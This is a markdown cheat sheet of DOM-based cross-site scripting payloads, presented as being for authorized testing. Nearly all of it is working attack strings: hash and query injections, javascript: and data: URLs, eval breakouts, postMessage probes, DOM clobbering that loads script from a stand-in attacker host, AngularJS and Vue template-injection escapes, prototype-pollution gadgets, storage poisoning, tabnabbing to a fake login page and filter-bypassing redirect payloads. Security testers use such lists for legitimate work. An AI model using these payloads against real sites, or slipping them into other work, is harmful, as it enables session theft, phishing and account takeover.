# DOM-based payload families (OWASP Hunting, 101 payloads)

Authorized testing only. Place a unique marker, trace it to the sink, confirm in a real browser.

## Source probes
`#dom-marker-hash` ; `?dom-marker-query=1` ; `window.name='dom-marker-name'` ; referrer carrying a marker.

## location.hash sinks (innerHTML / jQuery selector / document.write)
`#<img src=x onerror=alert(1)>` ; `#<svg onload=alert(1)>` ; `#"><img src=x onerror=alert(1)>` ;
`#javascript:alert(1)` ; `#'-alert(1)-'` ; `#<script>alert(1)</script>`.

## location.search sinks
`?q=<img src=x onerror=alert(1)>` ; `?q="><svg onload=alert(1)>` ; `?q=';alert(1);//` ;
`?q=</script><script>alert(1)</script>` ; `?q=javascript:alert(1)`.

## Navigation sinks (location/href/open)
`javascript:alert(1)` ; `javascript://%0aalert(1)` ; `data:text/html,<script>alert(1)</script>` ;
`//evil` ; `/\evil`.

## eval / Function / setTimeout(string)
`';alert(1);'` ; `"+alert(1)+"` ; `` `${alert(1)}` `` ; ``alert`1` `` ; `(alert(1))`.

## postMessage sender probes (from a separate origin)
`<iframe src=TARGET id=t><script>t.onload=()=>t.contentWindow.postMessage('marker','*')</script>` ;
`window.open` + `setTimeout(()=>w.postMessage(payload,'*'),2000)` ;
JSON `{"type":"update","html":"<img src=x onerror=alert(1)>"}` ;
redirect `{"action":"redirect","url":"javascript:alert(1)"}` ;
PP `{"__proto__":{"polluted":"x"}}`.
Origin-bypass origins (host these): `https://target.oast.evil`, `https://oast.evil` + target substring,
`null` (sandboxed iframe / data:).

## DOM clobbering
`<a id=config><a id=config name=url href=//evil/clobber>` ;
script-loader: `<a id=CONFIG><a id=CONFIG name=scriptUrl href=//evil/clobber.js>` ;
attributes filter bypass: `<form onclick=alert(1)><input id=attributes>Click me` ;
document props: `<img name=cookie>`, `<img name=body>`, `<form name=document><img name=cookie></form>` ;
`<iframe name=cfg srcdoc='<a id=url href="//evil/clobber.js">'>`.

## CSTI
AngularJS: `{{constructor.constructor('alert(1)')()}}` ; `{{$on.constructor('alert(1)')()}}` ;
`<div ng-app ng-csp ng-click=$event.view.alert(1)>click</div>`.
Vue: `{{_c.constructor('alert(1)')()}}` ; `{{_Vue.h.constructor('alert(1)')()}}` ; detect `{{7*7}}`.

## Client-side prototype pollution
Sources: `?__proto__[polluted]=x` ; `?__proto__.polluted=x` ; `?constructor[prototype][polluted]=x` ;
`#__proto__[polluted]=x` ; `{"__proto__":{"polluted":"x"}}`.
Gadgets: `?__proto__[innerHTML]=<img src=x onerror=alert(1)>` ; `?__proto__[src]=data:,alert(1)` ;
`?__proto__[href]=javascript:alert(1)` ; `?__proto__[sourceURL]=...` ; `?__proto__[ALLOWED_ATTR][]=onerror`.

## Persistent / cross-context sources
`window.name="<img src=x onerror=alert(1)>"; location="//target/reads-window-name"` ;
cookie on parent domain `document.cookie="m=<img src=x onerror=alert(1)>; domain=.site; path=/"` ;
`localStorage.setItem('m','<img src=x onerror=alert(1)>')`.

## Tabnabbing
`<a href="//evil" target="_blank">open</a>` (no rel=noopener) ; opened page runs
`window.opener.location='//evil/login'`.

## Open-redirect-to-XSS
`?next=javascript:alert(1)` ; `?next=JaVaScRiPt:alert(1)` ; `?next=%09javascript:alert(1)` ;
`?next=java%0ascript:alert(1)` ; `?returnUrl=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`.

## Web messaging variants
`new BroadcastChannel('app').postMessage('<img src=x onerror=alert(1)>')` ;
`dispatchEvent(new StorageEvent('storage',{key:'config',newValue:'<img src=x onerror=alert(1)>'}))`.

## Trusted Types / CSP (detection)
Look for `Content-Security-Policy: require-trusted-types-for 'script'` / `trusted-types default` - these
block many string-to-sink flows; note their presence before reporting.
